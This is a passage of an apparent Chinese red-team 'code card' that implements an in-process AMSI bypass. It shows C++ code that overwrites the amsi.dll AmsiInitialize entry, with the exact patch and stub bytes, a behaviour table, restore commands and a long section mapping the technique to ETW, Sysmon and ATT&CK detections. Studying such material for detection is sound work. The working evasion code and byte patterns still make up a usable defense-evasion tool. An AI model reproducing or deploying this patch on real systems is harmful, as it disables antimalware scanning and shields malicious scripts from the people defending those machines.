        emitLog("INFO", 1, "query.ok", 0, "entry baseline: MEM_IMAGE protect=" + formatHex32(baseline) + " entry_len=" + std::to_string(kOrigLen));
        guard.addr = initAddr;
        guard.baseline = baseline;
        guard.orig = readEntryBytes(initAddr, kOrigLen);
        // 6) --restore：只恢复入口，不写备份、不执行探针
        if (opt.restore) return runRestore(opt, fullPath, guard);
        // 7) 幂等：入口已是本卡已知补丁时不再写入
        std::vector<uint8_t> current = readEntryBytes(initAddr, kOrigLen);
        if (isKnownPatch(current)) {
            emitLog("WARN", 1, "patch.already_patched", 0, "AmsiInitialize entry already contains a known patch; no change");
            return 0;
        }
        // 8) 修改前写备份；写入被拒按 E_PERM 退出且尚未改内存
        std::string backupText = buildBackupText(guard.orig);
        DWORD berr = 0;
        if (!writeBackupFile(opt.backupFile, backupText, berr, why)) {
            int rc = (berr == ERROR_ACCESS_DENIED) ? 4 : 2;
            throw PatchError(rc, rc == 4 ? "E_PERM" : "E_INTERNAL", why);
        }
        emitLog("INFO", 1, "backup.written", 0, "original 16-byte entry saved before patch", nullptr, kOrigLen);
        // 9) 探针导出在补丁前解析，避免依赖补丁后的模块内部状态
        AmsiExports ex{};
        if (opt.probe) {
            if (!resolveExport(hmod, "AmsiOpenSession", ex.openSession, why) ||
                !resolveExport(hmod, "AmsiScanBuffer", ex.scanBuffer, why))
                throw PatchError(2, "E_INTERNAL", why);
            ex.init = reinterpret_cast<PFN_AmsiInitialize>(initAddr);
        }
        // 10) 写入补丁并在成功时回读校验；applyPatch 失败时 guard 可能已置位，由 catch 回滚
        DWORD perr = 0;
        if (!applyPatch(initAddr, baseline, opt.patchMode, guard, perr, why)) {
            // 权限被拒归 4；回读不符归 3（E_VERIFY）；其余系统调用错误归 2
            int rc = (perr == ERROR_ACCESS_DENIED) ? 4 : (perr == ERROR_BAD_FORMAT) ? 3 : 2;
            const char* sc = (rc == 4) ? "E_PERM" : (rc == 3) ? "E_VERIFY" : "E_INTERNAL";
            throw PatchError(rc, sc, why);
        }
        std::vector<uint8_t> after = readEntryBytes(initAddr, kOrigLen);
        std::vector<uint8_t> expect = (opt.patchMode == "fail") ? buildFailPatch()
                                   : buildJumpPatch(reinterpret_cast<uint64_t>(guard.stub));
        if (!std::equal(expect.begin(), expect.end(), after.begin()))
            throw PatchError(3, "E_VERIFY", "readback verification mismatch");
        // 11) 探针：符合预期则继续；访问冲突/异常结果触发回滚并按 E_VERIFY 退出
        if (opt.probe) {
            std::wstring appW = toWide(opt.appName.c_str());
            if (appW.empty()) throw PatchError(1, "E_ARG", "app_name cannot be converted to UTF-16");
            bool needRollback = false;
            if (!runProbe(opt, ex, appW, needRollback, why)) {
                if (needRollback) {
                    DWORD rerr = 0; std::string rwhy;
                    if (!rollbackGuard(guard, rerr, rwhy)) {
                        emitLog("ERROR", 2, "patch.rollback", 2, "rollback failed after probe failure: " + oneLine(rwhy, 160), "E_INTERNAL: rollback failed");
                        return 2;
                    }
                    emitLog("WARN", 3, "patch.rollback", 3, "entry restored after probe failure", ("E_VERIFY: " + why).c_str());
                }
                throw PatchError(3, "E_VERIFY", why);
            }
        } else {
            emitLog("INFO", 1, "probe.skipped", 0, "--no-probe: AMSI chain not invoked");
        }
        // 12) 正常结束：不再回滚，进程退出即回收已改页与桩页；需要进程内恢复用 --restore
        guard.armed = false;
        emitLog("INFO", 1, "run.ok", 0, "patch applied and probe finished; process exit discards in-process changes");
        return 0;
    } catch (const PatchError& e) {
        // 受控失败：若入口已改动则先回滚并记录结果，再输出 fatal 并返回原错误码
        if (guard.armed) {
            DWORD rerr = 0; std::string rwhy;
            if (!rollbackGuard(guard, rerr, rwhy))
                emitLog("ERROR", 2, "patch.rollback", 2, "rollback failed: " + oneLine(rwhy, 160), "E_INTERNAL: rollback failed");
            else
                emitLog("WARN", e.code, "patch.rollback", e.code, "entry restored after failure", e.detail.c_str());
        }
        emitLog("ERROR", e.code, "fatal", e.code, std::string(e.shortCode) + ": " + e.detail, e.detail.c_str());
        return e.code;
    } catch (const std::exception& ex) {
        // 未预期标准异常统一归 E_INTERNAL(2)，并尽量回滚入口
        if (guard.armed) {
            DWORD rerr = 0; std::string rwhy;
            if (!rollbackGuard(guard, rerr, rwhy))
                emitLog("ERROR", 2, "patch.rollback", 2, "rollback failed: " + oneLine(rwhy, 160), "E_INTERNAL: rollback failed");
            else
                emitLog("WARN", 2, "patch.rollback", 2, "entry restored after unexpected exception");
        }
        emitLog("ERROR", 2, "fatal", 2, oneLine(std::string("unexpected exception: ") + ex.what(), 200), "E_INTERNAL: std::exception");
        return 2;
    }
}
}  // namespace
// main：仅转调匿名命名空间内的 run，异常与回滚已在 run 内处理。
int main(int argc, char** argv) { return run(argc, argv); }
```
条件：见卡头前提；整程序只对当前进程地址空间内的 `amsi.dll!AmsiInitialize` 操作；`--probe` 默认开启，`--no-probe` 跳过下游调用；正常结束时进程立即退出，由系统回收入口页改动与桩页。
检测/噪声：整卡运行会在补丁窗口内产生 `amsi.dll` 入口字节改写、页保护短暂 RWX、方案 B 私有 RX 桩页、初始化失败或空上下文调用以及可能的访问冲突；自产日志写到 `stderr`，系统侧观测见下节。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不读取配置、不加载模块、不碰内存 | 0 | `E_OK` |
| `--selftest` | 完成四层配置合并与格式校验，`stdout` 输出 `selftest ok: mode=... patch_hex=...` 或 `stub_hex=... jump_template_hex=...`；不调用 `LoadLibraryW`/`VirtualAlloc`/`VirtualProtect` | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| `amsi.dll` 未加载且未给 `--load` | 记 WARN `module.not_loaded` 与 `run.ok`（skipped），不改任何内存 | 0 | `E_OK` |
| `amsi.dll` 未加载且给 `--load` | 在自有隔离进程内 `LoadLibraryW(L"amsi.dll")`；失败退出，不写内存 | 0（成功）或 1 | `E_NOT_FOUND` |
| 正常方案 A（`fail`） | 校验 System32 路径与导出 → 读 16 字节基线 → 写备份 → 写 6 字节 `B8 05 00 00 80 C3` → 刷新缓存/恢复保护/回读 → `AmsiInitialize` 返回失败且 `ctx==NULL`；默认记 `probe.short_circuit` | 0 | `E_OK`（`patch.applied`/`probe.init`） |
| 正常方案 B（`null-context`） | 写 15 字节桩页（RW→RX）→ 入口写 12 字节 `48 B8 .. FF E0` 跳转 → `AmsiInitialize` 返回 `S_OK`、`ctx==NULL` → 以 `NULL` 调用 `AmsiOpenSession`/`AmsiScanBuffer` | 0（无访问冲突）或 3（访问冲突并回滚） | `E_OK` / `E_VERIFY`（`probe.access_violation`/`patch.rollback`） |
| 方案 A 加 `--force-call-chain` | `AmsiInitialize` 失败后仍以 `NULL` 上下文调用 `AmsiOpenSession`；返回失败 HRESULT 记 `probe.chain_failed`；若触发访问冲突则回滚退出 3 | 0 或 3 | `E_OK` / `E_VERIFY` |
| 入口已是本卡已知补丁 | 记 WARN `patch.already_patched`，不写内存、不覆盖已有备份 | 0 | `E_OK`（幂等） |
| `--restore` 且入口等于原字节 | 不写内存，记 `restore.not_needed` | 0 | `E_OK` |
| `--restore` 且入口为已知补丁 | 读备份 `orig_hex`（缺失时从磁盘 System32 `amsi.dll` 导出表重算 16 字节），写回并恢复基线保护 | 0 | `E_OK`（`backup.read`/`disk.orig`/`restore.applied`） |
| `--restore` 遇到未知入口字节 | 拒绝写回，避免覆盖其它产品钩子，记 `restore.unknown_bytes` | 3 | `E_VERIFY` |
| 非 x64 构建 | 编译后运行期拒绝，不加载模块、不写内存 | 3 | `E_VERIFY`（`fatal`） |
| `GetProcAddress` 导出缺失或不在 `amsi.dll` 映像内 | 记 `fatal`，不调用 `VirtualProtect` | 2 | `E_INTERNAL` |
| 加载的 `amsi.dll` 路径不是 System32 | 记 `module.reject`，不改内存，退出 3 | 3 | `E_VERIFY` |
| 入口非 `MEM_COMMIT`/`MEM_IMAGE`、不可访问或 16 字节跨区域 | 在 `VirtualProtect` 之前拒绝 | 3 | `E_VERIFY`（`fatal`） |
| 备份文件创建/写入被拒（`ERROR_ACCESS_DENIED`） | 尚未改内存即退出 | 4 | `E_PERM`（`fatal`） |
| 备份文件写入其它 I/O 错误 | 尚未改内存即退出 | 2 | `E_INTERNAL`（`fatal`） |
| `VirtualProtect` 改 RWX 返回 `ERROR_ACCESS_DENIED` | 未写字节或回滚入口；CFG/CIG/ACG/EDR 页面保护下的预期失败面（未实测） | 4 | `E_PERM` |
| `VirtualAlloc`/`VirtualProtect`/`FlushInstructionCache` 其它错误 | 释放已分配桩页并回滚入口 | 2 | `E_INTERNAL` |
| 写入后回读不符或探针结果与方案不符 | 回滚 16 字节原内容并恢复基线保护，记 `patch.rollback` | 3 | `E_VERIFY` |
| 探针在 `AmsiInitialize`/`AmsiOpenSession`/`AmsiScanBuffer` 触发 SEH 访问冲突 | `__except` 捕获异常码，记 `probe.access_violation`，回滚入口并释放桩页 | 3（回滚失败为 2） | `E_VERIFY` / `E_INTERNAL` |
| 显式 `--config` 或 `CSKF_CONFIG` 不存在 | 不继续合并，退出 1 | 1 | `E_ARG` |
| JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容 | 文件层拒绝 | 3 | `E_JSON` |
| 配置已知字段非字符串 | 拒绝 | 3 | `E_VERIFY` |
| `--log-level`/`<LOG_LEVEL>`/`<PATCH_MODE>` 非枚举、`<APP_NAME>` 格式不符、`--backup`/`--config` 路径非法 | 参数/配置校验失败 | 1 | `E_ARG` |
| 低于 `<LOG_LEVEL>` 的事件 | 不写 `stderr`，正常流程仍按原退出码结束 | — | — |

## 对应检测观测

以下观测点按库内 [AMSI 检测映射](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/检测映射.md) 第 1–4 节、[AMSI 机制与源码拆解](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md) 与 [AmsiScanBuffer 补丁卡](../../../../检测响应/免杀与终端规避/代码卡/规避/AMSI/AmsiScanBuffer补丁.md) 的观测口径整理；本卡只做文档核对，未在实机采集事件，具体事件号与字段名以目标 Windows/PowerShell 版本 manifest 为准，规则名与阈值**写卡时回填**。

- **`amsi.dll` 入口改写与私有可执行桩页**：按 PE 导出表定位 `AmsiInitialize` RVA 后比对入口前 6/12 字节是否为 `B8 05 00 00 80 C3` 或 `48 B8 ?? ?? ?? ?? ?? ?? ?? ?? FF E0`，并把 `amsi.dll` 的 `.text` 与磁盘 `C:\Windows\System32\amsi.dll` 逐节比对；**不要固定 RVA 或全文件搜字节**，以免跨版本失效或误报其它返回 `0x80000005` 的函数。方案 B 还会在当前进程留下一个 `MEM_PRIVATE`、`PAGE_EXECUTE_READ` 的 4 KiB 页，内容以 15 字节桩 `48 85 D2 74 07 48 C7 02 00 00 00 00 31 C0 C3` 开头，可按私有可执行页枚举与桩字节特征检查（合法 JIT/运行时也会分配私有可执行页，需结合模块与调用上下文）。对应 YARA/Sigma 规则名与阈值**写卡时回填**。
- **AMSI 初始化/扫描 ETW 事件缺失或异常**：PowerShell 7.x 在 `Microsoft-Windows-PowerShell/Analytic` 的 `PSEventId.Amsi_Init`（`PSTask.Amsi`）记录 `state` 与 `context`（库内 [检测映射](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/检测映射.md) 第 2.1 节）。方案 A 使初始化失败，预期出现 `init-True` 与后续 `ScanContent-InitFail`，之后不再出现 `AmsiScanBuffer-*`；若宿主检查 `HRESULT` 后停止，则 AMSI operational 日志与 Defender `Microsoft-Windows-Windows Defender/Operational` 1116/1117 对应检出也会缺失。方案 B 返回 `S_OK` 但上下文为空，宿主可能继续进入空上下文调用并得到失败 HRESULT 或异常；具体在 PowerShell/其他宿主的字段与取值随运行时版本变化，本库未实测。Analytic 通道默认不落盘，需显式开启，因此「没看到事件」不能直接等于「没有发生」；`Microsoft-Windows-AMSI/Operational` 的默认启用状态与字段同样按本机 manifest 核对，未入库规则名**写卡时回填**。
- **后续 `AmsiScanBuffer` 调用异常与访问冲突**：本卡探针用 SEH 捕获异常，异常码经 `probe.access_violation` 记入自产日志；若真实宿主未捕获空上下文访问冲突，则表现为宿主进程崩溃，可能产生 `Application Error`（事件 1000）或 Windows 错误报告相关事件以及进程异常退出（Sysmon 1/进程审计可对照时间窗）。未开 SEH 保护的一次性调用只会表现为进程终止与缺少后续 AMSI 扫描事件。该现象与具体 `amsi.dll`/调用方版本相关，不能假定必然崩溃；应结合初始化状态 ETW、入口字节与进程崩溃事件联合判断。
- **页保护变更、Sysmon 与 ETW-TI**：`VirtualProtect` 把 `MEM_IMAGE` 页从 `PAGE_EXECUTE_READ`（`0x20`）临时改为 `PAGE_EXECUTE_READWRITE`（`0x40`）再恢复，同时方案 B 用 `VirtualAlloc`/`VirtualProtect` 把私有页从 `PAGE_READWRITE` 改为 `PAGE_EXECUTE_READ`。具备用户态钩子或 ETW-TI 消费能力的 EDR 可观察 `VirtualProtect`/`NtProtectVirtualMemory`/`VirtualAlloc` 与写入；ETW-TI `Microsoft-Windows-Threat-Intelligence` 需 ELAM + PPL/Anti-Malware-Light 准入，普通 Sysmon/ETW 会话收不到，且具体 Task/Keyword/字段随 build 变化。同进程改页与写入口**不产生** Sysmon 10（`ProcessAccess`，`GrantedAccess` 含 `PROCESS_VM_WRITE` 0x20/`PROCESS_VM_OPERATION` 0x8）；直接运行靶场 EXE 可见 Sysmon 1（`ProcessCreate`）与 4688；`--load` 触发 `LoadLibraryW` 时可见 Sysmon 7（`ImageLoad`：`ImageLoaded=\System32\amsi.dll`）。Sysmon 25（`ProcessTampering`）是否覆盖 6–12 字节入口改写需在配置开启后实测，本库未验证。字段与配置见 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)；Sigma/YARA 方向见 [Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)。
- **脚本块日志与内容线索对照**：`Microsoft-Windows-PowerShell/Operational` 4104（`ScriptBlockId`、`Path`、`ScriptBlockText`，以 manifest 为准）不因本补丁而失效；若目标进程是 PowerShell，可用「4104 有脚本块文本，但同一时间窗缺 `AmsiScanBuffer-*`/Defender 1116，或出现 `init-True`/`ScanContent-InitFail`」做时间对照。4104 文本中出现 `AmsiInitialize`、`amsi.dll`、`GetProcAddress`、`VirtualProtect`、`LoadLibrary("amsi.dll")`、`B8 05 00 00 80 C3`、`amsiContext` 共现只作加权线索，合法安全工具与调试器也会使用这些 API。库内方向见 [无文件执行与脚本引擎：检测映射](../../../../检测响应/内存与执行环境/无文件执行与脚本引擎/检测映射.md) 第 2.1 节与 [AMSI 检测映射](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/检测映射.md) 第 2.2 节。
- **ATT&CK 回填**：`T1562.001`（Impair Defenses: Disable or Modify Tools，<https://attack.mitre.org/techniques/T1562/001/>；Windows，战术 Defense Evasion/TA0005），对应「改写 AMSI 初始化导出、使上下文无法建立或返回空上下文以削弱扫描」这一类防御削弱；库内该卡专属检测规则映射条目与规则名**写卡时回填**。

## 清理与回滚

- 程序内回滚：补丁写入后若回读校验或探针失败、探针触发 SEH 访问冲突，或发生 `PatchError`/标准异常，`run` 的 `catch` 调用 `rollbackGuard`，用 `guard.orig` 的 16 字节原内容经 `writeEntryBytes` 写回入口、恢复 `baseline` 页保护并 `VirtualFree` 释放方案 B 的桩页，记 `patch.rollback`；`PatchGuard` 析构兜底处理仍 `armed` 的状态；正常成功路径 `guard.armed=false`，进程退出即回收入口页改动与桩页（内存属进程私有）。
- `--restore` 手工恢复：在同一靶场进程仍运行时执行 `AmsiInitialize返回失败补丁.exe --restore --backup ./amsi_init_backup.txt`（或完全省略 `--restore` 以外参数使用默认备份），程序读备份中的 `orig_hex` 写回 16 字节并恢复基线保护；备份缺失时可指定 `--backup` 指向不存在路径或不删默认备份，让程序从磁盘 System32 `amsi.dll` 的 PE 导出表重算原字节（仅当当前入口是本卡已知补丁形态时允许写回）。恢复后复验：用内存扫描或导出表对比工具确认 `AmsiInitialize` 入口 16 字节与磁盘 `amsi.dll` 一致、`VirtualQuery` 的 `Protect` 回到 `PAGE_EXECUTE_READ`（`0x20`），且自写桩页不再存在。
- 进程与虚拟机：补丁只作用于当时运行的自有靶场进程；结束该自建测试进程（例如对已确认的自建 PID 执行 `Stop-Process -Id <TARGET_PID> -Force`）或关闭隔离测试虚拟机并恢复测试前快照即可丢弃所有内存改动。若回滚失败导致入口处于不可预期状态，优先结束自建靶场进程或恢复快照，不手工改写系统目录中的 `amsi.dll` 文件。
- 删除测试产物：删除编译产生的 `AmsiInitialize返回失败补丁.exe`、`.obj`、备份文件 `amsi_init_backup.txt`、重定向的 `stderr` 日志与临时 `cskf.json`；核对仓库中只保留本卡 Markdown，无二进制、日志、备份与配置残留。
- 恢复环境设置：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_LOG_LEVEL`、`CSKF_APP_NAME`、`CSKF_PATCH_MODE`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_LOG_LEVEL CSKF_APP_NAME CSKF_PATCH_MODE`）；若为采集临时启用 PowerShell Analytic 通道、AMSI operational 日志、Sysmon 配置或 ETW 会话，用备份配置恢复并停掉自建会话，删除采集到的 `.etl`/`.evtx` 副本；复验 `Get-ChildItem Env:CSKF_*` 为空、事件采集配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符命名与四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-192 需求行与交付约定。
- [AMSI 机制与源码拆解](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md)、[AMSI 检测映射](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/检测映射.md)：AMSI 调用链、初始化与扫描语义、PowerShell 状态事件、检测面与盲区。
- [AmsiScanBuffer 补丁卡](../../../../检测响应/免杀与终端规避/代码卡/规避/AMSI/AmsiScanBuffer补丁.md)（R-C2X-29）、[AMSI 反射降级卡](../../../../检测响应/免杀与终端规避/代码卡/规避/AMSI/AMSI反射降级.md)（R-C2X-30）：相邻机制对照与检测口径；本卡未复制其源码。
- [nf-amsi-amsiinitialize.md](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/上游原文/sdk-api/sdk-api-src/content/amsi/nf-amsi-amsiinitialize.md)、[nf-amsi-amsiopensession.md](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/上游原文/sdk-api/sdk-api-src/content/amsi/nf-amsi-amsiopensession.md)、[nf-amsi-amsiscanbuffer.md](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/上游原文/sdk-api/sdk-api-src/content/amsi/nf-amsi-amsiscanbuffer.md)、[ne-amsi-amsi_result.md](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/上游原文/sdk-api/sdk-api-src/content/amsi/ne-amsi-amsi_result.md)：API 签名、参数与返回语义、上下文句柄与扫描结果枚举。
- [无文件执行与脚本引擎：检测映射](../../../../检测响应/内存与执行环境/无文件执行与脚本引擎/检测映射.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)、[Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)：4104 字段、Sysmon 事件与规则方向。
- [来源说明：AMSI 架构与绕过](../../../../参考资料/来源说明/红队与对抗/AMSI架构与绕过.md) 与 [来源说明：MicrosoftDocs win32 AMSI 与 ETW](../../../../参考资料/来源说明/红队与对抗/MicrosoftDocs-win32-AMSI与ETW.md)：上游许可、归档版本与取得记录（静态阅读，未实机验证）。

### 官方文档与上游出处（取得日期 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| AmsiInitialize function (amsi.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-amsiinitialize> | 库内归档 commit `656e9656bfaef34dd29cd7ee9e1146aec17e924c`，文档 `ms.date 12/05/2018` | 文档 CC BY 4.0，代码 MIT |
| AmsiOpenSession / AmsiScanBuffer / AMSI_RESULT (amsi.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-amsiopensession> ；<https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-amsiscanbuffer> ；<https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result> | 同上归档 commit，文档 `ms.date 12/05/2018` | 文档 CC BY 4.0，代码 MIT |
| Antimalware Scan Interface (AMSI) 门户与 How AMSI helps | Microsoft（MicrosoftDocs/win32） | <https://learn.microsoft.com/en-us/windows/win32/amsi/antimalware-scan-interface-portal> ；<https://learn.microsoft.com/en-us/windows/win32/amsi/how-amsi-helps> | 库内归档 commit `bc82a65f74ef2c4f2f44a3d7db5f7cfebfdc3583` | CC BY 4.0 |
| VirtualProtect / VirtualAlloc / FlushInstructionCache / LoadLibraryW / GetProcAddress / VirtualQuery | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualalloc> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-flushinstructioncache> ；<https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-loadlibraryw> ；<https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-getprocaddress> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualquery> | Windows SDK 10.0.22621 | 文档 CC BY 4.0 |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际版本以卡内 `cl` 输出为准） | 官方文档与工具许可见对应页面 |
| MITRE ATT&CK：T1562.001 Impair Defenses: Disable or Modify Tools | The MITRE Corporation | <https://attack.mitre.org/techniques/T1562/001/> | 页面版本以官方站点为准 | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可

本文与所附 C++17 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、事件编号、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；相邻卡片的源码未并入本卡源码、不构成再授权。文中不包含真实 C2 地址、令牌、凭据、密钥与真实恶意代码，示例地址、时间戳与测试字符串均为虚构或隔离靶场占位值。

取得日期：2026-12-23。
